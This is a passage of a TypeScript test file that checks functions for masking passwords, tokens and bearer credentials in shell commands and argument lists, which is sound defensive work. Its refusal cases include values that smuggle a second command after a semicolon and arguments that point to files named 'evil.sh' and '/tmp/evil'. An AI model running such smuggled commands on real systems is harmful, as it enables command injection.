    [`'{"password"\r\n  :\r\n  "${value}"}'`],
    [`"{\\"password\\":\n  \\"${value}\\"}"`],
    [`'user:         app\npassword:     ${value}'`],
    [`'user:         app\npassword:     "${value}"'`],
  ])("hides a value far behind its name: %#", (body) => {
    const shown = maskCommand(`curl -d ${body} https://x.test`);
    expect(shown?.text).toBe(`curl -d ${body.replace(value, "…")} https://x.test`);
    expect(maskSecrets(body, null)).toBe(body.replace(value, "…"));
  });

  it("does not take the next command for a value", () => {
    for (const text of ["echo token:\nmake all", "TOKEN=\nmake all", "echo 'token'\nmake all"])
      expect(maskCommand(text)?.text).toBe(text);
  });

  it("leaves what is empty, or a variable, alone", () => {
    for (const text of [
      `-d "{\\"password\\":\\"\\",\\"a\\":\\"b\\"}"`,
      `-d "{\\"password\\":\\"$PASS\\"}"`,
      `-d "{\\"password\\":\\"\${PASS}\\"}"`,
      `sh -c "./x --password \\"$PASS\\""`,
      `grep 'password="' src`,
      `grep "token='" src`,
      `password="" ./x ""`,
      `echo "the \\"token\\" is gone"`,
    ])
      expect(maskCommand(text)).toEqual({ text, hidden: 0 });
  });
});

describe("secrets in a list of words that somebody approves", () => {
  const value = fake("", "hunter", 2);
  const words = (list: readonly string[]) => maskWords(list)?.map((word) => word.text) ?? null;

  const hidden: [string[], string[]][] = [
    [
      ["./x", "--password", value, "--v"],
      ["./x", "--password", "…", "--v"],
    ],
    [
      ["./x", `--password=${value}`],
      ["./x", "--password=…"],
    ],
    [
      ["env", `DB_PASSWORD=${value}`, "./x"],
      ["env", "DB_PASSWORD=…", "./x"],
    ],
    [
      ["sudo", "mysql", `-p${value}`, "prod"],
      ["sudo", "mysql", "-p…", "prod"],
    ],
    [
      ["curl", "-su", `ann lee:${value}`, "x"],
      ["curl", "-su", "ann lee:…", "x"],
    ],
    [
      ["curl", `-uann:${value}`, `--user=bob:${value}`],
      ["curl", "-uann:…", "--user=bob:…"],
    ],
    [
      ["curl", "-H", `Authorization: Bearer ${value.repeat(2)}`],
      ["curl", "-H", "Authorization: Bearer …"],
    ],
    [
      ["x", "Bearer", value.repeat(2)],
      ["x", "Bearer", "…"],
    ],
    [
      ["sh", "-c", `./a\n./x --token ${value}`],
      ["sh", "-c", "./a\n./x --token …"],
    ],
    [
      ["helm", "--set", `password=${value},tag=v2`],
      ["helm", "--set", "password=…,tag=v2"],
    ],
    [
      ["sh", "-c", `echo\n${fake("ghp_", "aB3", 12)}`],
      ["sh", "-c", "echo\nghp_…"],
    ],
  ];
  it.each(hidden)("hides plain values: %#", (list, shown) => {
    expect(words(list)).toEqual(shown);
    const count = shown.join("").split("…").length - 1;
    expect(maskWords(list)?.reduce((sum, word) => sum + word.hidden, 0)).toBe(count);
  });

  it("takes the whole word for the secret, but for a list with other parts", () => {
    expect(words(["./x", `--password=${value},b=c`])).toEqual(["./x", "--password=…"]);
    expect(words(["env", `DB_PASSWORD=${value},b=c`])).toEqual(["env", "DB_PASSWORD=…"]);
  });

  it("takes linear time on many words", () => {
    const started = performance.now();
    maskWords(Array.from({ length: 30_000 }, (_, i) => `logs/${String(i)}.txt`));
    expect(performance.now() - started).toBeLessThan(1_000);
  });

  const visible: string[][] = [
    ["./deploy.sh", "--env", "production"],
    ["./x", "--token", "$TOKEN"],
    ["./x", "--password", "", "y"],
    ["mysql", "--password", "-h", "db"],
    ["mysql", "-p", "prod"],
    ["curl", "-u", "ann", "x"],
    ["ssh", "-p2222", "host"],
    ["ansible-playbook", "--private-key", "/home/ann/.ssh/deploy"],
    ["x", "--token-file=/run/secrets/token"],
    ["echo", "a … b"],
  ];
  it.each(visible.map((list) => [list]))("shows what is no secret: %j", (list) => {
    expect(words(list)).toEqual(list);
  });

  // The value ends where the word does, so what a shell would cut off is a part of the secret.
  const refused: string[][] = [
    ["./x", `--password=${value};tail`],
    ["./x", `--password=${value}'tail`],
    ["./x", `--password=${value} two`],
    ["./x", "--password", `${value}!`],
    ["./x", "--password", `${value}\ntwo`],
    ["mysql", `-p${value}!`],
    ["curl", "-u", `ann:${value}!`],
    ["curl", `-uann:${value}!`],
    ["env", `TOKEN=${value}…`],
    ["env", "TOKEN=./evil.sh", "x"],
    ["x", "--token", "/tmp/evil"],
    ["x", pem("BEGIN", "RSA")],
  ];
  it.each(refused.map((list) => [list]))("cannot be hidden safely: %#", (list) => {
    expect(maskWords(list)).toBeNull();
  });
});
